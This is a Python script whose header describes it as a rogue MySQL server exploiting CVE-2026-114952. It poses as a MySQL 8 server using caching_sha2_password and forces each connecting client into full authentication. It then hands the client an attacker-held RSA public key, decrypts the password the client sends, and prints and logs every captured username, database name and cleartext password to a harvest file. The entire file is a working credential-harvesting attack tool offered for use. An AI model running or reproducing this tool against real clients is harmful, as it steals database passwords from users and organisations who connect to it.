#!/usr/bin/env python3
# Windows/Linux rogue MySQL server for CVE-2026-114952 (caching_sha2 full-auth harvest)
# Usage: python rogue_win.py [bind_host] [bind_port]
import socket, struct, os, sys, time, threading
from cryptography.hazmat.primitives.serialization import load_pem_private_key
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives import hashes
HERE=os.path.dirname(os.path.abspath(__file__))
KEY=os.environ.get("ROGUE_KEY", os.path.join(HERE,"key.pem"))
PUB=os.environ.get("ROGUE_PUB", os.path.join(HERE,"pub.pem"))
BIND=sys.argv[1] if len(sys.argv)>1 else "127.0.0.1"
PORT=int(sys.argv[2]) if len(sys.argv)>2 else 13306
CAPS=0x1|0x4|0x8|0x200|0x2000|0x8000|0x80000|0x200000
_priv=load_pem_private_key(open(KEY,"rb").read(), None)
_pub=open(PUB,"rb").read()
def pkt(seq,p): return struct.pack("<I",len(p))[:3]+bytes([seq&0xff])+p
def recv_pkt(s):
    h=b""
    while len(h)<4:
        c=s.recv(4-len(h))
        if not c: raise EOFError
        h+=c
    ln=h[0]|h[1]<<8|h[2]<<16; seq=h[3]; b=b""
    while len(b)<ln:
        c=s.recv(ln-len(b))
        if not c: raise EOFError
        b+=c
    return seq,b
def parse_user(p):
    try:
        caps=struct.unpack_from("<I",p,0)[0]; i=4+4+1+23
        j=p.index(b"\0",i); user=p[i:j].decode(errors="replace"); i=j+1
        if caps&0x200000: ln=p[i]; i+=1
        elif caps&0x8000: ln=p[i]; i+=1
        else: ln=0
        i+=ln
        db=""
        if caps&0x8 and i<len(p):
            j=p.index(b"\0",i); db=p[i:j].decode(errors="replace")
        return user,db
    except Exception: return "?",""
def xor(a,b): return bytes(x^b[i%len(b)] for i,x in enumerate(a))
def serve(s,addr):
    try:
        s.settimeout(10); nonce=os.urandom(20)
        g=b"\x0a"+b"8.0.0-rogue\0"+struct.pack("<I",1)+nonce[:8]+b"\0"+struct.pack("<H",CAPS&0xffff)
        g+=b"\x2d"+struct.pack("<H",2)+struct.pack("<H",CAPS>>16)+bytes([21])+b"\0"*10+nonce[8:]+b"\0"+b"caching_sha2_password\0"
        s.sendall(pkt(0,g)); seq,resp=recv_pkt(s); user,db=parse_user(resp)
        s.sendall(pkt(seq+1,b"\x01\x04")); seq+=2
        seq2,req=recv_pkt(s)
        if req[:1]!=b"\x02": return
        s.sendall(pkt(seq2+1,b"\x01"+_pub)); seq=seq2+2
        seq3,ct=recv_pkt(s)
        plain=_priv.decrypt(ct, padding.OAEP(mgf=padding.MGF1(hashes.SHA1()),algorithm=hashes.SHA1(),label=None))
        pw=xor(plain,nonce)
        if pw.endswith(b"\0"): pw=pw[:-1]
        print("[+] harvested %s@%s db=%s password=%s"%(user,addr[0],db,pw.decode(errors="replace")),flush=True)
        with open(os.path.join(HERE,"harvest_win.txt"),"a") as f:
            f.write("user=%s db=%s password=%s\n"%(user,db,pw.decode(errors="replace")))
        s.sendall(pkt(seq3+1,b"\x00\x00\x00"+struct.pack("<H",0)+struct.pack("<H",0)))
        time.sleep(0.3)
    except Exception as e:
        print("[-]",addr,repr(e),flush=True)
    finally:
        try: s.close()
        except: pass
srv=socket.socket(); srv.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
srv.bind((BIND,PORT)); srv.listen(32)
print("[*] rogue mysql on %s:%d"%(BIND,PORT),flush=True)
while True:
    c,a=srv.accept(); threading.Thread(target=serve,args=(c,a),daemon=True).start()
